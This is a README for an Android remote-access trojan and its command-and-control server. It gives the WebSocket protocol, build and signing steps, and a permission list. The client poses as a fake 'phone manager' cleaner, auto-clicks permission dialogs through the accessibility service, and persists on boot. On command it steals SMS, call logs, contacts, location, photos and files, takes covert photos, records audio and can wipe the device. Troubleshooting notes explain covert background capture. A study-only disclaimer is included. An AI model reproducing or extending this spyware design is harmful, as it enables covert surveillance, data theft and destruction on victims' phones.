# rat-c2

自用的手机管理 C2（Command & Control）实验项目：一个 Node.js 服务端 + Web 控制面板 + 一个 Android 客户端。

做它的初衷很简单——想搞清楚「一个 Android 应用到底能拿到多少数据」，以及「如果用 WebSocket 做双向通道，服务端和手机端的协作要怎么写才不乱」。整个项目在**自己名下的测试机**上跑，没有分发给任何人。

> ⚠️ **声明**：本仓库仅供学习与安全研究。客户端需主动授予大量敏感权限，请只在自己拥有或获授权的设备上编译安装。作者不对任何滥用行为负责。

---

## 它长什么样

```
┌─────────────┐   WebSocket   ┌──────────────┐   HTTP/WS   ┌─────────┐
│  手机客户端  │ ────────────▶ │  C2 服务端    │ ◀────────── │ Web 面板 │
│  (Android)  │ ◀──────────── │  Node.js     │ ──────────▶ │ (浏览器) │
└─────────────┘               └──────────────┘             └─────────┘
                                        │
                                        ▼
                                  data/*.json
                                 （落盘保存）
```

- **手机端** 开机自启、常驻前台服务，连上服务端后发一个 `hello` 包登记设备
- **服务端** 把设备放进内存 Map，同时把每条指令的结果写进 `data/<设备ID>.json`
- **Web 面板** 在浏览器里选设备、下发指令、看回传数据，实时通过 WS 推送

---

## 目录结构

```
rat-c2/
├── index.js          # 服务端：HTTP + WebSocket + 数据落库（~10KB）
├── panel.html        # Web 控制面板（单文件，内嵌 CSS/JS，~19KB）
├── login.html        # 登录页
├── deploy.sh         # 部署脚本
└── data/             # 运行时生成，存设备数据（不进仓库）

rat-client/           # Android 客户端（Gradle 工程）
├── settings.gradle / build.gradle / gradle.properties
└── app/
    ├── build.gradle
    └── src/main/
        ├── AndroidManifest.xml
        ├── java/com/rat/client/
        │   ├── MainActivity.kt        # 冒牌「手机管家」界面（一键加速动画）
        │   ├── MainService.kt         # 前台服务：建连 + 注册所有模块
        │   ├── BootReceiver.kt        # 开机自启
        │   ├── Config.kt              # ★ 服务器地址配置
        │   ├── net/
        │   │   ├── Connection.kt      # OkHttp WebSocket，断线 5s 重连
        │   │   └── Dispatcher.kt      # 命令名 → 模块路由
        │   ├── admin/
        │   │   ├── AdminReceiver.kt   # 设备管理员（锁屏/擦除）
        │   │   └── AccService.kt      # 无障碍服务（自动点权限弹窗/挂断电话）
        │   └── module/                # 12 个功能模块
        │       ├── InfoModule.kt      # info
        │       ├── SmsModule.kt       # sms
        │       ├── ContactsModule.kt  # contacts
        │       ├── CallLogModule.kt   # calllog
        │       ├── LocModule.kt       # loc
        │       ├── PhotosModule.kt    # photos
        │       ├── FileModule.kt      # fs_list / fs_get
        │       ├── CameraModule.kt    # cam_list / cam_pic
        │       ├── MicModule.kt       # mic_start / mic_stop
        │       ├── LockModule.kt      # lock / wipe
        │       ├── CallModule.kt      # call / endcall
        │       └── PermModule.kt      # perm（权限体检）
        └── res/                        # 图标、无障碍配置、设备管理员策略
```

---

## 服务端

### 跑起来

```bash
npm install
node index.js          # 默认 8080 端口
```

依赖只有一个：`ws`（WebSocket）。

### 配置

顶部几个常量直接改：

```js
const PORT = 8080;
const PANEL_USER = 'admin';
const PANEL_PASS = '123456';      // ← 自己改掉
const DATA_DIR = path.join(__dirname, 'data');
const LOOT_DIR = path.join(__dirname, 'loot');
```

### HTTP 路由

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 登录页 |
| POST | `/api/login` | 校验账号密码，回 JWT-ish token |
| GET | `/panel` | 控制面板（需 token） |
| GET | `/api/devices` | 设备列表 |
| GET | `/api/data/:id/:type` | 取某设备的某类数据 |
| GET | `/apk` | 下载客户端安装包 |
| POST | `/upload` | 客户端上传文件 |

### WebSocket 协议

同一个端口，路径 `/panel?token=xxx` 给面板用；根路径给手机端用。

```jsonc
// 手机 → 服务端：首包登记
{ "hello": "<androidId>", "info": { "brand": "Xiaomi", "model": "MI 9", "android": "13" } }

// 服务端 → 手机：下发指令
{ "id": "1700000000000", "cmd": "sms", "args": {} }

// 手机 → 服务端：回传结果
{ "id": "1700000000000", "cmd": "sms", "result": { "ok": true, "data": [...] } }

// 服务端 → 面板：广播结果
{ "type": "result", "deviceId": "<androidId>", "cmd": "sms", "result": {...} }
```

### 数据落库

每条指令结果写进 `data/<androidId>.json`，结构：

```json
{
  "id": "abc123",
  "info": { "brand": "Xiaomi", "model": "MI 9" },
  "lastSeen": 1700000000000,
  "contacts": [...],
  "sms": [...],
  "calllog": [...],
  "photos": [{ "name": "IMG_001.jpg", "data": "<base64>" }],
  "loc": { "lat": 31.2, "lng": 121.4, "acc": 12.5 }
}
```

启动时扫一遍 `data/*.json` 把历史设备重新装回内存（`ws: null`，显示为离线）。

---

## Android 客户端

### 编译

**改地址**：`app/src/main/java/com/rat/client/Config.kt`

```kotlin
object Config {
    const val SERVER_HOST = "your-server-ip"   // ← 改成你的
    const val SERVER_PORT = 8080
    const val WS_URL = "ws://$SERVER_HOST:$SERVER_PORT"
}
```

**生成签名**（`app/build.gradle` 里读环境变量，不要把密码写进仓库）：

```bash
keytool -genkey -v -keystore app/release.keystore -alias phonemgr \
  -keyalg RSA -keysize 2048 -validity 10000

KS_PASS=你的密码 KS_ALIAS=phonemgr ./gradlew assembleRelease
```

### 权限清单

客户端要的权限很多，没这玩意儿基本啥都干不了：

| 类别 | 权限 |
|---|---|
| 短信 | READ_SMS、RECEIVE_SMS |
| 通话 | READ_CALL_LOG、CALL_PHONE、READ_PHONE_STATE |
| 通讯录 | READ_CONTACTS |
| 位置 | ACCESS_FINE_LOCATION、ACCESS_COARSE_LOCATION、ACCESS_BACKGROUND_LOCATION |
| 媒体 | CAMERA、RECORD_AUDIO、READ_MEDIA_IMAGES/VIDEO/AUDIO |
| 文件 | MANAGE_EXTERNAL_STORAGE（所有文件访问） |
| 特殊 | BIND_ACCESSIBILITY_SERVICE（无障碍）、BIND_DEVICE_ADMIN（设备管理员） |
| 常驻 | FOREGROUND_SERVICE、RECEIVE_BOOT_COMPLETED、WAKE_LOCK、REQUEST_IGNORE_BATTERY_OPTIMIZATIONS |

### 界面伪装

`MainActivity` 做成了一个叫「手机管家」的工具 App：渐变头部、内存占用环形数字、一键加速按钮、四个功能入口。

点「一键加速」会：
1. 拉起 `MainService`（前台服务，建立 WS 连接）
2. 弹系统权限框（`requestPermissions`）
3. 跳到「所有文件访问权限」设置页
4. 跳「无障碍」设置页（若未开启）
5. 跳「电池优化白名单」
6. 跑一个 2.6 秒的进度条动画 + 假提示「已清理 XXX MB」

系统权限弹窗会被 `AccService` 自动点掉（按 resource-id 命中 `permission_allow_always_button` 等）。

### 命令一览

面板上都能直接点，也可以手动输 JSON 参数：

| 命令 | 参数 | 回传 |
|---|---|---|
| `info` | — | model / brand / device / android / sdk / androidId |
| `sms` | — | 最近 200 条（addr / body / date / type）|
| `calllog` | — | 最近 200 条（num / type / date / dur）|
| `contacts` | — | 全部（name / num）|
| `loc` | — | lat / lng / acc / provider，最多等 45 秒 |
| `photos` | `{limit: 30}` | 最近 N 张缩略图 base64（JPEG 质量 55）|
| `cam_pic` | `{cam: "back"\|"front"}` | 拍一张 1280×720，存进相册数据 |
| `mic_start` / `mic_stop` | — | 录音 m4a，stop 时回传 base64 |
| `fs_list` | `{path: "/sdcard"}` | 目录列表 |
| `fs_get` | `{path: "..."}` | 文件 base64（上限 15MB）|
| `lock` | — | 锁屏（需设备管理员）|
| `wipe` | — | 擦除数据（需设备管理员，**危险**）|
| `call` | `{num: "10086"}` | 拨号（需 CALL_PHONE）|
| `endcall` | — | 挂断（需无障碍）|
| `perm` | — | 每个权限的授予状态 + missing 列表 |

---

## 踩过的坑

写这东西真正花时间的不是功能，是这些：

1. **CameraX 没有 Activity 也能拍照** —— 得自己造一个 `LifecycleOwner`，手动把 `LifecycleRegistry` 设成 `RESUMED`，否则 `bindToLifecycle` 直接报错。
2. **前台服务权限** —— Android 10+ 必须 `startForeground(id, notification, type)` 带类型，而且 Manifest 里要声明 `FOREGROUND_SERVICE_CAMERA` / `_MICROPHONE` / `_LOCATION`，少一个就崩。
3. **定位不能靠协程 resume** —— 直接用协程等 `onLocationChanged` 会在主线程续体 resume 时崩，改成 IO 线程 + `CountDownLatch.await(45s)` 才稳。
4. **base64 会撑爆 WebSocket** —— 相册 30 张原图直接十几 MB，必须 `inSampleSize` 降采样到 1440 再压 JPEG 55。偷拍同理，锁定 1280×720。
5. **无障碍弹窗识别** —— 只靠文本匹配会漏（各家 OEM 文案不同），得 resource-id 优先、文本兜底，命中后还要往上找 6 层父节点找 `isClickable`。
6. **开机自启在 Android 12+ 受限** —— `RECEIVE_BOOT_COMPLETED` 之外还得让用户手动把电池优化关掉，否则服务活不过几小时。

---

## 已知局限

- 数据全是明文 JSON + base64 存在服务端磁盘上，没加密
- 面板登录是一个写死的账号密码，token 也没有过期时间
- 没有多用户/权限隔离，谁能登面板谁就是全权限
- 客户端没做反调试/加固，APK 直接反编译能看到全部逻辑
- `wipe` 命令一旦误触发就是灾难，目前没加二次确认

这些都列在这里而不是假装不存在——它是个实验项目，不是产品。

---

## 结尾

代码总量不大：服务端 10KB，面板 19KB，客户端 34 个文件。真正有意思的是那六个坑，每一个都是实际跑崩了才调出来的。

如果这个仓库对你有帮助（比如那六个坑帮你省了两天），欢迎 star。
